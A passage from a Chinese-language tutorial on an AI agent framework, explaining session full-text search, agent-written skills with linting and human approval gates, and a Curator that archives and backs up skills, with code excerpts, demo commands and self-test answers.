        truncated = len(summary) > self.max_chars
        if truncated:
            summary = summary[: self.max_chars].rstrip() + "…"
        result = {"query": query, "hits": hits, "summary": summary, "truncated": truncated}
        self.calls.append(result)
        return result
```

逐段看：`search` 接收 `query`、`limit`、`exclude_session`（排除当前会话自己的历史）；`summarizer` 默认把每条命中写成一行"出处 + 片段"；摘要超过 `max_chars`（默认 1200）就截断到上限并补省略号，`truncated` 字段告知调用方这是被截过的结果。真实工程的截断口径更细：单条消息内容有 `max_content_len=1200` 的发现性上限，片段高亮标记由严格脱敏后的锚点消息重建，不能事后从 FTS 片段里反解出敏感词。

并发连接的串行化：`SessionStore` 持有一条 `check_same_thread=False` 的 SQLite 连接，Gateway 平台线程与并发子代理可能同时访问它；`check_same_thread=False` 只关掉了线程归属检查，并没有加锁，并发写会触发 `InterfaceError` 或读到中间状态。mini 版用 `threading.RLock` 包了一个 `_locked` 装饰器，把每次连接访问串行化（可重入锁允许同一方法内再调另一个加锁方法）；真实工程的持久化层在连接获取与事务边界上做了同类并发保护。

查询安全化与摘要排除：FTS5 的 MATCH 表达式有自己的语法（引号、前缀星号、布尔算子），直接把用户查询拼进去会被当成查询表达式解析。mini 的 `fts_query` 把每个词加引号、词间 OR，最多取前 12 个词，空查询退化为 `""`；真实工程 `_sanitize_fts5_query` 配合 `_or_relaxed_query` 做同类转义，召回不足时再放松词项。压缩摘要在真实工程里有单独前缀清单（`[CONTEXT COMPACTION`、`[CONTEXT SUMMARY]:`），浏览与检索结果不把摘要句当成独立事实重复命中；mini 不做该排除，教学口径上知道这条差异即可。

压缩出的子会话能不能被检索到：能。子会话的摘要消息同样入 FTS 索引（mini 里只要有文本就入索引），所以按旧关键词仍能命中压缩后的延续会话；父会话的原始消息仍完整保留在库里，`/resume` 或沿血缘回查时可读回。分工上：记忆回答"我记得的稳定事实"，检索回答"上次我们具体怎么说的、出处在哪"。

什么时候搜历史而不是靠记忆：问题涉及旧会话里的具体数值、报价清单、某次对比结论时，靠记忆配额放不下；问题只是稳定偏好或环境事实时，直接用 volatile 层快照即可。工具调用是模型自主发起的——它在当前上下文判断信息不足时才搜，而不是每轮无脑全量检索。分工边界落到工程上：MEMORY.md/USER.md 只放每轮必带的稳定事实，配额内；会话库存全量历史，按需召回。一条事实如果只在某次任务里出现过一次、后续大概率不再被直接引用，就留在会话库里等检索；跨任务稳定成立的口径才写进记忆。检索召回的片段带出处，模型可以回查原文，避免把摘要里的二手结论当成事实长期携带。

为什么这样设计 / 代价是什么：检索把"长期记忆"从常驻配额改成按需付费，代价是多一次 SQLite 查询和一段摘要进上下文，且召回质量受词面重合度限制（FTS5 不做语义向量检索，换个说法就可能漏召）。这也是第 29 章"记忆 vs 检索"取舍的一条：检索补得了容量，补不了词面不重合的语义漂移；外部提供者（第 16 章）可以接向量式召回，属于另一条扩展路线。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_13
```

或单独运行：

```
python demos\demo_13_session_search.py
```

应看到快照 `outputs/expected/demo_13_session_search.txt` 的关键输出：

- FTS5 召回 3 条：`- hit: {"citation": "[s_<ID>:1]", "snippet": "BOM [线束] [单价] 对比 方案A 方案B", "title": "线束成本对比"}`，压缩子会话与供应商会话各命中一条。

- 排除当前会话后命中数下降：`- 排除 A 后命中条数: 2`，且 `排除后不含 A: True`。

- 不相关查询有兜底：`- 兜底文案: 没有找到与「电池 热管理」相关的历史会话。`

- 血缘回溯：`- depth: 1`，`children of A: ['s_<ID>']`，父会话仍完整可查。

### 五、自测题与答案

1. 哪些消息会进 FTS5 索引，哪些不会？为什么？

答案：有文本内容的 user/assistant/tool 消息入索引；工具调用的 JSON 参数、空内容消息不入。工具调用参数是结构化数据，词面匹配会产生噪声，且其中可能含敏感参数；mini 对应 `append` 里的 `content.strip() and role in (...)` 判断。

2. 检索为什么要带 `[session:seq]` 出处，而不是只把片段文本还给模型？

答案：出处让模型可以沿会话键回查完整原消息，也让事后排障、轨迹追溯能定位到具体会话与序号；片段经过截断和高亮，脱离出处无法独立核验。真实工程还会记录召回行的数据使用标记，把当次召回绑定到发起回合。

3. 压缩产生的子会话被检索到之后，父会话的历史还在吗？

答案：在。压缩只产生父子血缘，父会话原始消息完整保留；检索命中子会话摘要，需要细节时沿 `parent_id` 回溯父会话。真实工程用 `end_reason=compression` 标记区分压缩分裂与委派血缘。

4. （面试追问）FTS5 全文检索和向量语义检索相比，做 agent 长期记忆各有什么短板？

答案：FTS5 靠词面重合，同义改写、跨语种、抽象概括会漏召，部署简单、无额外模型依赖；向量检索按语义近邻召回，能跨说法找相似内容，但需要嵌入模型、向量库与索引维护，召回结果还可能带近邻噪声。Hermes 内置走 FTS5，语义式召回留给外部记忆提供者扩展（第 16 章）。

## 第 14 章 技能自写：SKILL.md 与 skill_manage

这一章讲 agent 怎样把"做过一次、值得复用的流程"沉淀成技能：`SKILL.md` 格式、渐进披露三层加载、`skill_manage` 的 create/patch 通道、建议性 linter、写入审批挂起与 `/learn`。对应案例 `demos/demo_14_skill_authoring.py`，快照 `outputs/expected/demo_14_skill_authoring.txt`，教学内核 `mini_hermes/skills.py`。

### 一、本章目标与前置

1. 说清技能目录结构与 agentskills.io 格式：`~/.hermes/skills/<name>/SKILL.md`，frontmatter 的 `name`/`description`，正文步骤与 `references/` 细则。

2. 掌握渐进披露（progressive disclosure）：索引只给名称+描述 → 命中后加载正文 → 细则再按需读 `references/`，避免技能库整体塞进上下文。

3. 理解 `skill_manage` 的写入链路：lint → 审批挂起 → 落盘 → 重扫索引；linter 是建议性的，硬性校验由独立校验器把关；`write_approval` 把每次写入挂起待审。

前置：第 10 章技能索引进系统 prompt；第 12 章"流程性内容做成技能、记忆只留指针"的分工；需要先读 `mini_hermes/skills.py` 的 `SkillRegistry`、`SkillManager`、`SkillLinter`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| SKILL.md | 单个技能的声明与正文，frontmatter + Markdown 正文 | `skills/<name>/SKILL.md` |
| 渐进披露 | 索引层只暴露 name+description，正文与细则分层按需加载 | `index_block / load_body / read_reference` |
| skill_manage | agent 侧技能写工具，动作 create/patch（含批量 operations） | `SkillManager.skill_manage` |
| linter | 对 SKILL.md 结构与约定做建议性检查， Findings 本身不阻止写入 | `SkillLinter.lint` / `lint_content` |
| write_approval | 技能写入先进入待审批队列，人工批准后才落盘 | `pending` 字典与 `approve/reject` |
| /learn | 从目录、URL 或口述流程生成技能草稿的命令路径 | `draft_skill_from_transcript` |

### 三、真实源码逐段讲解

结论先行：技能是 agent 在运行时自己写、自己改的流程知识。与记忆条目不同，技能正文不常驻上下文：系统 prompt 里只有一张"名称 + 描述"的索引，模型判断哪个技能相关时才加载正文，正文中的细则再指向 `references/` 文件。写入通道被 linter、审批挂起和锁三道闸门保护。

linter 的定位在源码注释里写得很明确：硬性校验（frontmatter 不可缺项、名称合法性）由独立校验器拦截；`lint_content` 是建议性同伴，编码 CONTRIBUTING 里人类评审会挑的约定问题，发现项交调用方决定，本身不阻断：

```
# ── hermes-agent/tools/skill_linter.py（第 209–220 行，文件共 227 行）
def lint_content(content: str, *, skill_dir: Optional[Path] = None) -> list[LintFinding]:
    """Lint raw SKILL.md *content*.

    ``skill_dir`` enables on-disk checks (name/dir match, dangling links, POSIX
    gating, forbidden files); without it only content checks run, which is what
    the create path needs before the file exists.
    """
    frontmatter, body = parse_frontmatter(content)
    findings = list(_check_frontmatter(frontmatter, skill_dir)) + list(_check_body(body, skill_dir))
    if skill_dir is not None:
        findings += _check_files(frontmatter, skill_dir)
    return findings
```

逐段看：`lint_content` 先解析 frontmatter，依次跑 `_check_frontmatter`（名称格式、名称与目录名一致、描述长度、营销词、元数据、平台值）与 `_check_body`（正文字数软预算、shell 工具名引用、缺失 When to Use 小节、事故日志式叙述、悬空引用链接）；只有给出 `skill_dir` 时才跑磁盘侧检查（POSIX 原语、禁用脚手架文件、references 数量）。真实工程的规则名是符号标识（如 `name-format`、`description-length`、`missing-section`）；mini 教学版把它们归并成 E001–E003 错误级与 W101–W105 警告级编码，口径一致：error 级问题不落盘，warning 级只提示。

`skill_manage` 是分发入口：动作分发、批量操作、后台复盘预检、审批网关、名称校验、互斥锁与审计账本都在这一条调用链上：

```
# ── hermes-agent/tools/skill_manager_tool.py（第 896–917 行，文件共 1076 行）
def skill_manage(
    action: str, name: str, content: str | None = None, category: str | None = None, file_path: str | None = None,
    file_content: str | None = None, old_string: str | None = None, new_string: str | None = None,
    replace_all: bool = False, absorbed_into: str | None = None, task_id: str | None = None,
    session_id: str | None = None, operations=None, _pending: list | None = None,
    _folders: set | None = None) -> str:
    """Dispatch to the action handler -> JSON string. ``operations`` (atomic batch shape,
    see _skill_manage_batch) overrides the flat fields. A batch passes ``_pending`` to collect each
    op's ``(folder written, publish step)`` instead of publishing an edit it may still undo, and
    ``_folders``, the only folders it can undo."""
    if operations is not None:
        return _skill_manage_batch(
            operations, default_name=name or None, task_id=task_id, session_id=session_id)
    if (preflight := _background_review_preflight(action, name)) is not None:
        return json.dumps(preflight, ensure_ascii=False)
    # Approval gate: skills are too large to review inline, so they always stage regardless
    # of origin; bypassed when replaying an approved staged write.
    args = dict(content=content, category=category, file_path=file_path, file_content=file_content,
                old_string=old_string, new_string=new_string, replace_all=replace_all,
                absorbed_into=absorbed_into)
    if (gate_result := _apply_skill_write_gate(action, name, **args)) is not None:
        return gate_result
```

逐段看：`skill_manage` 优先接收 `operations` 批量单元；`_background_review_preflight` 处理后台复盘语境；`_apply_skill_write_gate` 是审批网关——技能体量太大不适合内联审阅，所以无论来源都先挂起，只有回放已批准的挂起写入才绕过；随后才做形状校验、名称校验，进入 `_skill_mutation_lock` 保护下的读-改-写窗口。真实工程还在窗口内捕获写入前的目录快照进只追加账本，保证任何执行者（人、agent、cron、子代理）的改动都可回溯。

mini 版把这条链路简化为 `_stage_or_write`：先看 linter 有没有 error 级问题，有则不落盘；没有则按 `write_approval` 决定是挂起待审还是直接写：

```
# ── mini_hermes/skills.py（第 197–219 行，文件共 267 行）
    def _stage_or_write(self, action: str, name: str, text: str, issues: list[dict[str, str]]) -> dict[str, Any]:
        errors = [i for i in issues if i["level"] == "error"]
        if errors:
            return {"success": False, "status": "lint_failed", "issues": issues,
                    "message": "linter 报错，未落盘（linter 是建议性的，但 error 级问题由调用方决定是否强制）"}
        if self.write_approval:
            self._seq += 1
            pid = f"pend_{self._seq:03d}"
            self.pending[pid] = {"id": pid, "action": action, "name": name, "text": text, "issues": issues, "ts": time.time()}
            self.audit.append({"action": action, "name": name, "result": "pending", "id": pid})
            return {"success": True, "status": "pending", "pending_id": pid, "issues": issues,
                    "message": "skills.write_approval=True：写入已挂起，等待人工批准"}
        return self._write(action, name, text, issues)

    def _write(self, action: str, name: str, text: str, issues: list[dict[str, str]]) -> dict[str, Any]:
        d = self._skill_dir(name)
        d.mkdir(parents=True, exist_ok=True)
        (d / SKILL_FILE).write_text(text, encoding="utf-8")
        self.registry.scan()
        self.audit.append({"action": action, "name": name, "result": "written"})
        return {"success": True, "status": "written", "name": name, "issues": issues,
                "path": str(d / SKILL_FILE).replace("\\", "/")}
```

逐段看：`errors` 只取 error 级问题，存在则返回 `lint_failed`；`write_approval=True` 时生成 `pend_NNN` 待审批项，记录动作、名称、正文与 linter 发现，审计结果记为 `pending`，索引里此时还看不到这个技能；批准后 `_write` 落盘并 `registry.scan()` 重扫索引，拒绝则审计记 `rejected:原因`。patch 动作在 `skill_manage` 里额外校验：技能必须存在、`old_text` 在正文里唯一命中，未命中或多义都拒绝。

硬性校验与建议性检查的分工：真实工程把不可缺项（frontmatter、名称合法性、目录名一致）放在独立校验器，先于锁与审批网关执行；linter 发现的是约定问题，调用方可以选择带 warning 落盘。description 受长度预算约束，是因为它直接进索引承担路由：模型只看名称+描述选型，描述越长、营销词越多，选型信号越模糊。create 与 patch 共用同一套校验与账本，批量 `operations` 作为全有或全无单元提交，避免技能目录出现半截写入。

渐进披露三层：第一层 `index_block` 只输出 `- name: description` 列表；第二层 `load_body` 在模型选定技能后读正文；第三层 `read_reference` 打开 `references/<rel>`，并做路径越界检查（resolve 后必须仍在技能目录内）。description 之所以有长度预算，是因为它直接承担路由职责：索引越长，模型选型信号越模糊——这也是 linter 警告描述过长的原因。

目录扫描与路径护栏：扫描器遍历 skills 目录下一级子目录，跳过以点开头的目录（`.archive`、`.curator_backups` 不参与索引），缺 SKILL.md 的目录直接忽略；`read_reference` 用 resolve 后的真实路径判断是否仍在技能目录内，防止 `../` 越界读到 profile 的其他位置。真实工程还记录技能来源标记（agent / bundled / hub），配合工具集分发与凭据守卫；Hub 拉取的技能在落盘前过独立扫描器，检查危险命令、外发脚本与明文凭据，命中即拦截。

`/learn` 与 Hub 安装：`/learn` 路径从一次成功对话（或目录、URL、口述流程）起草 SKILL.md，真实工程由 `agent/learn_prompt.py` 组织提示词与模型总结；mini 的 `draft_skill_from_transcript` 抽取助手回合里的工具调用与结论，生成 When to use / Steps 骨架。Hub 安装侧有独立扫描器：拉取社区技能前检查危险命令、脚本与凭据引用，命中即拦截；这部分与本地写入闸门口径一致，都是"技能来源不可信时先审再用"。

为什么这样设计 / 代价是什么：技能自写把流程经验变成可累积资产，代价是 agent 写出来的技能会随时间漂移、重复、过期——描述重复、正文变长、步骤过时，所以需要第 15 章的 Curator 定期修剪。另外，技能正文不常驻上下文，换来的是索引成本固定；代价是相关技能的正文要在命中后再加载一轮，多一次工具往返。这个"自写必退化"的判断是第 15 章和第 29 章的核心前提之一。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_14
```

或单独运行：

```
python demos\demo_14_skill_authoring.py
```

应看到快照 `outputs/expected/demo_14_skill_authoring.txt` 的关键输出：

- create 落盘：`- create: {"issues": [], "name": "bom-summary", "path": ".../skills/bom-summary/SKILL.md", "status": "written", "success": true}`；索引第一层为 `<available_skills>` 包裹的名称+描述。

- linter 直接演示：`- 缺 frontmatter: [{'level': 'error', 'code': 'E001', 'message': '缺少 frontmatter（--- 开头）'}]`；名称不一致、疑似密钥分别报 E003、W103。

- 审批挂起：`- pending: {"issues": [], "message": "skills.write_approval=True：写入已挂起，等待人工批准", "pending_id": "pend_001", "status": "pending", "success": true}`；挂起未落盘时索引不可见，approve 后才 `written`。

- 锁定技能再写被拒：`- 锁定写入被拒: SkillLockError: 技能 frozen-skill 已 lock：任何写入都拒绝（含 --yolo、`。

### 五、自测题与答案

1. 渐进披露为什么要把索引、正文、references 分三层，而不是把所有技能正文都放进系统 prompt？

答案：技能数量增长后，正文全量入 prompt 会击穿上下文并推高每轮 token；索引层只留名称+描述，固定成本，正文按需加载，细则再进 references。依据：`index_block`/`load_body`/`read_reference` 三层分离，linter 的正文软预算也是同一思路。

2. linter 报 warning 级问题会阻止写入吗？error 级呢？

答案：warning 不阻止，只是提示（描述过长、缺 When to Use、营销词等）；error 级（缺 frontmatter、名称缺失或与目录不符、疑似凭据）在 mini 与真实工程的调用方口径下不落盘。真实工程另有独立硬性校验器把关不可缺项，linter 只承担约定建议。

3. `write_approval` 开启后，待审批技能在索引里可见吗？批准前模型能不能调用它？

答案：不可见。挂起项只存在待审批队列，落盘并 `scan()` 之后才进索引；批准前模型无法按名称选中该技能。mini 对应 `_stage_or_write` 的 pending 分支与 `registry.scan()` 时机。

4. （面试追问）agent 自己写的技能为什么可能"越写越长"，linter 的正文软预算在防什么？

答案：技能在多轮复盘中被反复 patch，正文容易堆进历史案例和临时步骤；skill_view 加载正文后会在后续每轮留在上下文里，长正文按轮次付费。软预算（真实工程约 24k 字符）提示作者把常驻规则留在 SKILL.md、把话题深度移到 references/，防止技能从"规则集"退化成"会话日志"。

## 第 15 章 技能自进化与 Curator

这一章讲技能库的"清洁工"：Curator 用辅助模型定期审查 agent 自写技能，做 active → stale → archived 生命周期迁移、重叠合并、过期修剪；归档可恢复、从不自动删除；运行前先打 tar.gz 备份；pin 与 lock 的保护边界各自不同。对应案例 `demos/demo_15_curator_lifecycle.py`，快照 `outputs/expected/demo_15_curator_lifecycle.txt`，教学内核 `mini_hermes/curator.py`。

### 一、本章目标与前置

1. 掌握技能生命周期状态机：active → stale → archived，触发依据是最近真实活动时间，从未用过的技能不因 use_count=0 被误归档。

2. 分清保护类型：pin（Curator 不归档）、lock（任何写入都拒绝）、bundled/hub 不可变；理解合并重叠的口径与"只归档不删除"。

3. 理解备份机制：每次真实巡检前先打 tar.gz 快照并修剪旧备份，归档可 `restore` 还原；后台复盘先 dry-run 出报告，由人批准后再实跑。

前置：第 14 章技能写入链路与 lock 检查；第 12 章记忆与技能的分工；需要先读 `mini_hermes/curator.py` 的 `Curator` 与 `CuratorReport`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| Curator | 后台定期审查技能库的辅助 agent 流程，做状态迁移与合并 | `agent/curator.py` |
| active / stale / archived | 技能三态：活跃 / 久未活动 / 已归档 | `apply_automatic_transitions` |
| pin | 钉住技能：Curator 永不归档，但不禁止改写 | frontmatter `pinned` |
| lock | 锁定技能：任何写入路径都拒绝，含 --yolo、cron、子代理、curator | frontmatter `locked` / `.usage.json` |
| 合并（consolidate） | 描述高度重叠的两个 active 技能并入较新者，旧者归档 | `_jaccard` 相似度 |
| 快照备份 | 巡检前把 skills/ 打成 tar.gz，保留最近若干份 | `snapshot_skills` / `backup()` |

### 三、真实源码逐段讲解

结论先行：第 14 章留下的问题是"自写技能会退化"。Curator 的应对不是删除，而是分层处置：先按活动时间标记 stale，再超龄归档；重叠的合并；全过程跳过 pinned、locked 与不可变技能；任何处置都先备份，归档可还原，永不硬删。

自动状态迁移在 `apply_automatic_transitions` 里完成。它取当前时间，算出 stale 与 archive 两个截止时间，逐技能判断：

```
# ── hermes-agent/agent/curator.py（第 210–234 行，文件共 1220 行）
def apply_automatic_transitions(now: Optional[datetime] = None) -> dict[str, int]:
    """Move every curator-managed skill between active/stale/archived based on its latest real activity; pinned skills are
    never touched. Built-ins are seeded with a baseline record on first sight so their inactivity clock starts NOW, not at epoch.
    Returns a counter dict."""
    from tools import skill_usage as _u

    now = now or datetime.now(UTC)
    stale_cutoff = now - timedelta(days=get_stale_after_days())
    archive_cutoff = now - timedelta(days=get_archive_after_days())
    # Cron-referenced skills are in use by definition (usage only bumps when a
    # job fires, so paused/rare jobs would age them out). Treat as pinned.
    protected = _cron_referenced_skills()
    counts = {"marked_stale": 0, "archived": 0, "reactivated": 0, "checked": 0, "seeded": 0}

    def _set(name: str, state: str, key: str) -> None:
        _u.set_state(name, state)
        counts[key] += 1

    from tools.skill_lock import is_locked_skill
    locked_names = _u.locked_skill_names()  # keyed by directory; rows carry the frontmatter name
    for row in _u.curated_report():
        counts["checked"] += 1
        name = row["name"]
        if row.get("pinned") or name in protected or (locked_names and is_locked_skill(name, locked_names)):
            continue
```

逐段看：`protected` 收集被 cron 任务引用的技能（任务只在触发时 bump 用量，暂停的低频任务会被误判老化，视同 pinned）；pinned、cron 受保护、locked 技能直接跳过；首次出现的技能先播种记录、锚定时钟，本轮不迁移；bundled 技能若用量记录早于首次见到，重新锚定一次。第 233 行的跳过条件把三类保护合在一起：`pinned or protected or is_locked_skill`。真实工程还有一条关键保护：`use_count == 0` 且锚点时间晚于 stale 截止的技能保持 active——没有使用记录不等于过期，不能把新技能误归档。

迁移之后的合并与备份在源码侧有独立模块。备份是巡检的前置动作，不是事后补救：

```
# ── hermes-agent/agent/curator_backup.py（第 183–223 行，文件共 529 行）
def snapshot_skills(reason: str = "manual", *, protect_ids: Optional[set[str]] = None) -> Optional[Path]:
    """Create a tar.gz snapshot of ``~/.hermes/skills/`` and prune old ones. Returns the snapshot dir, or None when
    skipped (disabled, skills dir missing, IO error) — logged at debug so the curator never aborts a pass over a
    backup failure. ``protect_ids`` survive the prune step (rollback protects its target)."""
    if not is_enabled():
        logger.debug("Curator backup disabled by config; skipping snapshot")
        return None
    skills, backups = _skills_dir(), _backups_dir()
    if not skills.exists():
        logger.debug("No ~/.hermes/skills/ directory — nothing to back up")
        return None
    if not _mkdir(backups, "backups dir", exist_ok=True):
        return None

    base_id = _utc_id()  # Two curator runs in the same second must not clobber each other: -NN suffix.
    snap_id = next(i for i in chain([base_id], (f"{base_id}-{n:02d}" for n in count(1))) if not (backups / i).exists())
    dest = backups / snap_id
    if not _mkdir(dest, "snapshot dir", exist_ok=False):
        return None

    archive = dest / _ARCHIVE_NAME
    try:
        with tarfile.open(archive, "w:gz", compresslevel=6) as tf:
            for entry in sorted(skills.iterdir()):
                if entry.name not in _EXCLUDE_TOP_LEVEL:
                    # arcname relative to skills/ so extraction drops back in cleanly; the filter excludes nested paths too.
                    tf.add(str(entry), arcname=entry.name, recursive=True,
                           filter=lambda ti: None if _excluded_member(ti) else ti)
        # Cron capture is additive and never fails the snapshot; the manifest records whether it happened so rollback can say "no cron data".
        _write_manifest(dest, reason, archive, _count_skill_files(skills), _backup_cron_jobs_into(dest))
        _sync_snapshot(dest)
    except (OSError, tarfile.TarError) as e:
        logger.debug("Curator snapshot failed: %s", e, exc_info=True)
        shutil.rmtree(dest, ignore_errors=True)  # clean up partial snapshot
        return None

    # A same-second id reuse after a prune (`...Z` next to a surviving `...Z-02`) sorts BELOW its sibling;
    # the snapshot just written must never be its own prune victim.
    _prune_old(keep=get_keep(), protect=(protect_ids or set()) | {snap_id})
    logger.info("Curator snapshot created: %s (%s)", snap_id, reason)
    return dest
```

逐段看：`snapshot_skills` 在备份被配置关闭、技能目录缺失或 IO 出错时返回 None，且不让备份失败中断巡检；快照目录用 UTC 时间戳命名，同秒冲突加 `-NN` 后缀；tar.gz 排除顶层备份目录与归档目录，写一份清单（含文件数、可选的 cron 任务备份），最后 `_prune_old` 按保留份数修剪旧快照，`protect_ids` 指定的快照不参与修剪。真实工程的归档走可恢复归档原语而不是 `rmtree`，误判合并可由 `hermes curator restore` 还原（对应源码 #29912）。

mini 版把状态迁移与合并压进 `Curator.run` 的两段循环：

```
# ── mini_hermes/curator.py（第 108–126 行，文件共 162 行）
        # 1) 自动状态迁移：active → stale → archived（跳过 pinned / locked / 非 agent 自写）
        for name, skill in list(registry.skills.items()):
            if skill.source != "agent":
                report.skipped_immutable.append(name)
                continue
            if skill.pinned:
                report.skipped_pinned.append(name)
                continue
            if skill.locked:
                report.skipped_locked.append(name)
                continue
            age_days = (now - skill.updated_ts) / 86400.0
            lifecycle = str(skill.front.get("lifecycle") or "active")
            if lifecycle == "active" and age_days >= self.stale_after_days:
                self._set_front(skill.path, lifecycle="stale")
                report.marked_stale.append(name)
            elif lifecycle == "stale" and age_days >= self.archive_after_days:
                self._archive(skill.path.parent)
                report.archived.append(name)
```

逐段看：第一段跳过 `source != "agent"` 的不可变技能（bundled/hub），再跳过 pinned、locked；`age_days` 按 `updated_ts` 计算，active 超 stale 阈值标 stale，stale 超 archive 阈值移入 `.archive`。第二段做合并：只在 agent 自写、未 pin、未 lock、active 的候选之间算描述字符二元组 Jaccard，≥0.55 视为重叠；保留较新者，把被并入者正文附在保留者之后并打上"合并自"标记，旧者归档。`CuratorReport.deleted` 永远是空列表——这是口径约束，不是疏忽。

审查依据是真实活动而非印象：迁移锚点取 `last_activity_at`，缺失时回退 `created_at`，再缺才锚到当前时间；`use_count=0` 只表示没有使用记录，不等于过期，新技能在 stale 截止之前保持 active。合并判断基于描述相似度，保留较新者；被并入者正文追加到保留者之后并留合并标记，原始版本留在备份与归档里可回滚。

pin 与 lock 的区别（高频面试点）：pin 是对 Curator 的保护：技能永不被归档/合并，但 agent 仍可 patch 它；lock 是对所有写入路径的保护：`skill_manage` 拒绝变更、`write_file`/`patch` 拒绝技能目录内路径、terminal 拒绝写向该目录的命令，`--yolo`、cron、子代理、curator 都不能绕过。锁定记录本身也被同一套规则保护，agent 不能自己解锁；用户本人在编辑器/CLI 的修改不被拦截。bundled（自带）与 Hub 安装技能在 Curator 视角属于不可变来源，不参与状态迁移与合并。

状态迁移的回流与保护细节：真实工程的状态机不是单向的：stale 技能若再次被使用（锚点时间晚于 stale 截止）会回退 active（reactivated），避免一次久未使用就被永久降级；cron 引用的技能视同 pinned，因为任务只在触发时 bump 用量，暂停的低频任务会被误判老化。备份修剪按保留份数进行，`protect_ids` 指定的快照不参与淘汰；审计账本记录每次变更的目录前后快照，任何执行者（人、agent、cron、子代理）的改动都可回溯。bundled 与 Hub 技能在 `curated_report` 里带 provenance，Curator 不对它们做归档或合并。

复盘流程的人机边界：真实工程 Curator 分 dry-run 与实跑：后台辅助 agent 先按 `CURATOR_REVIEW_PROMPT` 产出报告（明确禁止调用 patch/create/delete 等变更动作），下游审阅者批准后才 `hermes curator run` 实跑。这条边界与第 14 章 write_approval 一致：自动流程可以建议，破坏性动作要人点头。

归档目录与备份的物理隔离：归档进入 `.archive/` 而不是混在 active 目录里；备份在 `.curator_backups/` 下按时间戳分目录，清单记录文件数与可选的 cron 备份。`restore` 把目录移回 skills 根并把生命周期重置为 active，误归档的技能可以重新被索引命中；备份目录与归档目录互相独立，回滚时不会污染当前技能库。

为什么这样设计 / 代价是什么：归档代替删除，误判可还原，代价是技能库会在 `.archive` 里累积历史版本，需要备份修剪机制兜底；合并重叠能减少重复路由，代价是被并入者的原始正文被折叠进保留者，需要审计账本与备份来回滚。Curator 本身是一个后台无人值守流程，所以它跳过 locked、不可变技能，并把最激进的动作限制在归档——这条安全边界在第 25 章无人值守场景还会再展开。

### 四、动手验证

在 `hermes_agent_tutorial` 目录下运行：

```
python demos\run_all.py --check demo_15
```

或单独运行：

```
python demos\demo_15_curator_lifecycle.py
```

应看到快照 `outputs/expected/demo_15_curator_lifecycle.txt` 的关键输出：

- 先备份再巡检：`- backup: .curator_backups/2026-01-01T00-00-01Z/skills.tar.gz`。

- 状态迁移：`- marked_stale: ['cost-summary']`，`- archived: ['vendor-quote']`；合并：`- merged: [('bom-a', 'bom-b')]`。

- 保护跳过：`- skipped_pinned: ['pinned-report']`，`- skipped_locked: ['locked-skill']`，`- skipped_immutable: ['bundled-note']`；`- deleted（Curator 从不删除）: []`。

- 可还原：`- restore 成功: True`，恢复后现存技能含 `vendor-quote`；关闭开关时 `disabled report marked_stale: []`。

### 五、自测题与答案

1. Curator 会不会把一个刚建好、还没用过的技能归档？

答案：不会。真实工程 `use_count == 0` 且锚点时间晚于 stale 截止时保持 active；mini 按 `updated_ts` 与阈值判断，新技能年龄不到阈值不会迁移。依据：`apply_automatic_transitions` 里对零用量技能的 continue 分支。

2. pin 和 lock 分别保护什么？locked 技能在 cron 任务里被改写会怎样？

答案：pin 只防 Curator 归档/合并，不防改写；lock 拒绝一切写入路径，cron、子代理、`--yolo`、curator 均不能绕过。cron 尝试写 locked 技能会被锁检查拒绝，目录内文件与终端写命令同样被拦。

3. 两个描述高度重叠的技能被合并后，被并入者的内容去哪了？还能找回吗？

答案：正文附到保留者之后并标注"合并自"，旧者目录移入 `.archive`；备份 tar.gz 与归档目录都可还原，审计账本记录了写入前快照。mini 对应 `merged_body` 追加与 `restore()` 回滚。

4. （面试追问）为什么 Curator 的"最大破坏性动作"是归档而不是删除？

答案：后台自动流程误判无法当场询问，删除不可逆；归档保留可还原路径，配合巡检前 tar.gz 备份，误判可恢复。真实工程归档走可恢复原语，只有用户前台主动删除才是硬删除（#29912）。

## 第 16 章 外部记忆提供者与用户建模

这一章讲记忆的扩展面：内置 MEMORY.md/USER.md 之外，`MemoryProvider` 抽象允许接入外部记忆系统；内置记忆与外部提供者并行、同时只激活一个；外部提供者的定位是用户建模与外部知识召回，不替代内置记忆。上下文引擎（ContextEngine）走同一套单选插件约束。对应案例 `demos/demo_16_memory_provider.py`，快照 `outputs/expected/demo_16_memory_provider.txt`，教学内核 `mini_hermes/memory.py`、`mini_hermes/plugins.py`。

### 一、本章目标与前置

1. 说出 `MemoryProvider` ABC 的核心钩子：`is_available / initialize / system_prompt_block / prefetch / sync_turn` 及工具挂载面。

2. 理解单选约束：`MemoryManager` 内置记忆永远第一，外部提供者最多一个；第二个提供者注册冲突报错，内置记忆不被覆盖。

3. 区分提供者定位：Honcho 式辩证用户建模持续加深"用户是谁"的模型，外部知识笔记按需召回；它们都不替代 MEMORY.md 的稳定事实配额。ContextEngine ABC 是压缩引擎的同构插件点，同样单选。

前置：第 12 章内置有界记忆；第 10 章 volatile 层注入；第 4 章插件发现与上下文 API。需要先读 `mini_hermes/memory.py` 的 `MemoryProvider`/`MemoryManager` 与 `mini_hermes/plugins.py` 的 `PluginContext`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| MemoryProvider | 外部记忆系统的抽象基类，定义生命周期与召回钩子 | `agent/memory_provider.py:131` |
| MemoryManager | 编排内置存储与外部提供者的门面：并行注入、fan-out 异常隔离 | `agent/memory_manager.py:205` |
| 用户建模（user modeling） | 从多轮对话中持续提炼用户画像与稳定倾向，如 Honcho 式辩证建模 | 提供者定位之一 |
| prefetch | 按当前查询向提供者召回相关片段，注入当轮 volatile 层 | `MemoryProvider.prefetch` |
| sync_turn | 轮末把用户/助手回合回写外部提供者 | `MemoryProvider.sync_turn` |
| ContextEngine | 上下文压缩引擎抽象基类，插件可替换默认压缩引擎，单选 | `agent/context_engine/contract.py:182` |

### 三、真实源码逐段讲解

结论先行：内置记忆回答"这个 agent 随身带着什么事实"；外部提供者回答"外部系统里还存了什么相关内容、用户画像有什么更新"。两者在 volatile 层并行注入，提供者之间互不相干；架构上每个 profile 的 MemoryManager 持有自己的提供者实例，避免多 profile 线程交错时串绑定。

`MemoryProvider` 是抽象基类，源码 docstring 写清了多路复用契约：提供者必须每次加载交出新实例，绑定只在 `initialize()` 的 hermes_home 上完成，不在模块/类级别留 profile 相关可变状态：

```
